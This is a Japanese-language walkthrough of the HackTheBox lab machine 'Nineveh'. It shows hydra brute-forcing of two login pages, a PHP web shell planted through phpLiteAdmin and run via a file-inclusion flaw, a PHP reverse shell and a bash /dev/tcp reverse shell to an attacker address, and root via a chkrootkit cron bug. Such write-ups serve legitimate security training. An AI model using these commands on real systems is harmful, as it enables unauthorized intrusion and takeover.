# Nineveh

| | |
|---|---|
| OS | Linux (Ubuntu) |
| Difficulty | Medium |
| 攻略日 | 2022-09-04 |
| 主要テクニック | ログインのブルートフォース / phpLiteAdmin によるPHPコード書き込み + LFI / chkrootkit の cron を悪用した権限昇格 |

> 注記: このページの画像は作成当時 imgur への外部リンクで記録していたため、本リポジトリには含まれていません（リンク切れの可能性あり）。必要なら貼り直します。

## Summary

HTTP/HTTPS 双方でディレクトリ探索を行い、2つのログインページを発見。両方を hydra でブルートフォースして認証情報を得る。HTTPS側の phpLiteAdmin (1.9.3) でDBファイルにPHPコードを書き込み、HTTP側に見つけた LFI と組み合わせて RCE を達成、リバースシェルを取得する。権限昇格は、root権限で定期実行される `chkrootkit` の既知の脆弱性（`/tmp/update` を実行してしまう）を悪用する。

## Recon

### nmap

```
$ sudo nmap -sSCV 10.10.10.43
PORT    STATE SERVICE  VERSION
80/tcp  open  http     Apache httpd 2.4.18 ((Ubuntu))
443/tcp open  ssl/http Apache httpd 2.4.18 ((Ubuntu))
| ssl-cert: Subject: commonName=nineveh.htb/organizationName=HackTheBox Ltd/...
```

80と443。SSL証明書から `nineveh.htb` というホスト名が得られる。

### nikto

```
$ nikto -h 10.10.10.43
+ /info.php: Output from the phpinfo() function was found.
```

`/info.php` で phpinfo() が公開されている。

### gobuster

HTTP側:

```
$ gobuster dir -u http://10.10.10.43/ -w raft-medium-directories.txt -x .php,.js,.html
/department  (Status: 301)
/server-status (Status: 403)
```

HTTPS側:

```
$ gobuster dir -k -u https://10.10.10.43/ -w raft-medium-directories.txt -x .php,.js,.html
/db          (Status: 301)
```

HTTPには `/department`、HTTPSには `/db` のログインページがある。

## Foothold

### ログインのブルートフォース

**HTTP `/department`**: 存在しないユーザーは "invalid username"、`admin` だと "Invalid Password!" とエラーが変わる。ユーザー名列挙ができるので `admin` が存在すると判断。

> 補足: エラーメッセージがユーザーの有無で変わるのは user enumeration 脆弱性。存在するユーザーを特定してからパスワードだけを総当たりでき、攻撃効率が上がる。

```
$ hydra -f -l admin -P rockyou.txt 10.10.10.43 http-post-form \
  '/department/login.php:username=^USER^&password=^PASS^:Invalid Password!'
[80][http-post-form] login: admin  password: <REDACTED>
```

**HTTPS `/db`** (phpLiteAdmin) も同様に hydra で突破。

```
$ hydra -f -l admin -P rockyou.txt -s 443 10.10.10.43 https-post-form \
  '/db/index.php:password=^PASS^&remember=yes&login=Log+In&proc_login=true:Incorrect password.'
[443][http-post-form] login: admin  password: <REDACTED>
```

### phpLiteAdmin + LFI による RCE

`/db` は phpLiteAdmin 1.9.3。PoC (exploit-db) の手順どおり、新規DB・テーブルを作成し、フィールドのデフォルト値にPHPを仕込む。

```php
<?php system($_GET['cmd']); ?>
```

作成したDBファイルは `/var/tmp/ninevehNotes.txt.php` として配置される。HTTP側 `/department` の `manage.php?notes=` が LFI になっているため、ここで書き込んだPHPファイルを読み込ませて実行する。

```
http://10.10.10.43/department/manage.php?notes=/var/tmp/ninevehNotes.txt.php&cmd=ls
```

`cmd` パラメータの結果が返り、RCE成立。

> 補足: phpLiteAdmin はSQLiteのDBファイルを `.php` 拡張子で生成できる。DBの中身（デフォルト値など）に書いたPHPが、ファイルがPHPとして読み込まれた瞬間に実行される。単体ではパスがわからず詰まりがちだが、別所のLFIと組み合わせると確実にRCEに持ち込める。

### リバースシェル

PHPが使えるので、PHPワンライナーでリバースシェルを取得。

```
php -r '$sock=fsockopen("10.10.14.9",12345);system("/bin/bash <&3 >&3 2>&3");'
```

```
$ sudo rlwrap nc -nlvp 12345
whoami
www-data
```

## Privilege Escalation

`www-data` でシェル取得後、`/tmp` に linpeas と pspy をアップロードして調査。pspy の結果が重要。

```
CMD: UID=0  | /bin/sh /usr/bin/chkrootkit
```

root権限で `chkrootkit` が定期実行されている。

```
$ searchsploit chkrootkit
Chkrootkit 0.49 - Local Privilege Escalation  | linux/local/33899.txt
```

PoC (33899) の手順:

1. `/tmp/update` という名前の実行ファイルを置く（中身はリバースシェル）
2. chkrootkit が root で実行されると `/tmp/update` を root 権限で実行してしまう

```bash
# /tmp/update
#!/bin/bash
/bin/bash -i >& /dev/tcp/10.10.14.9/12345 0>&1
```

nc で待ち受けると、定期実行のタイミングで root シェルが降ってくる。

```
id
uid=0(root) gid=0(root) groups=0(root)
```

> 補足: `chkrootkit` 0.49以前は `/tmp/update` が存在するとそれをフルパス指定せず実行してしまうバグがある（$SLAPPER_FILES の処理）。root の cron で動いているバイナリ・スクリプトを pspy で見つけたら、それが呼ぶ外部ファイルを書き換え/設置できないか必ず確認する。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

## Lessons Learned

- ログインページのエラーメッセージの差異（user enumeration）は、ブルートフォースの前提条件として常に確認する。
- 管理ツール（phpLiteAdmin等）単体で詰まっても、LFI など別の脆弱性と組み合わせることでRCEに到達できる。「コード書き込み」と「コード実行」は別々の脆弱性でよい。
- 権限昇格は pspy での cron/プロセス監視が強力。root が実行するスクリプトが参照する外部ファイルは最優先の攻撃対象。
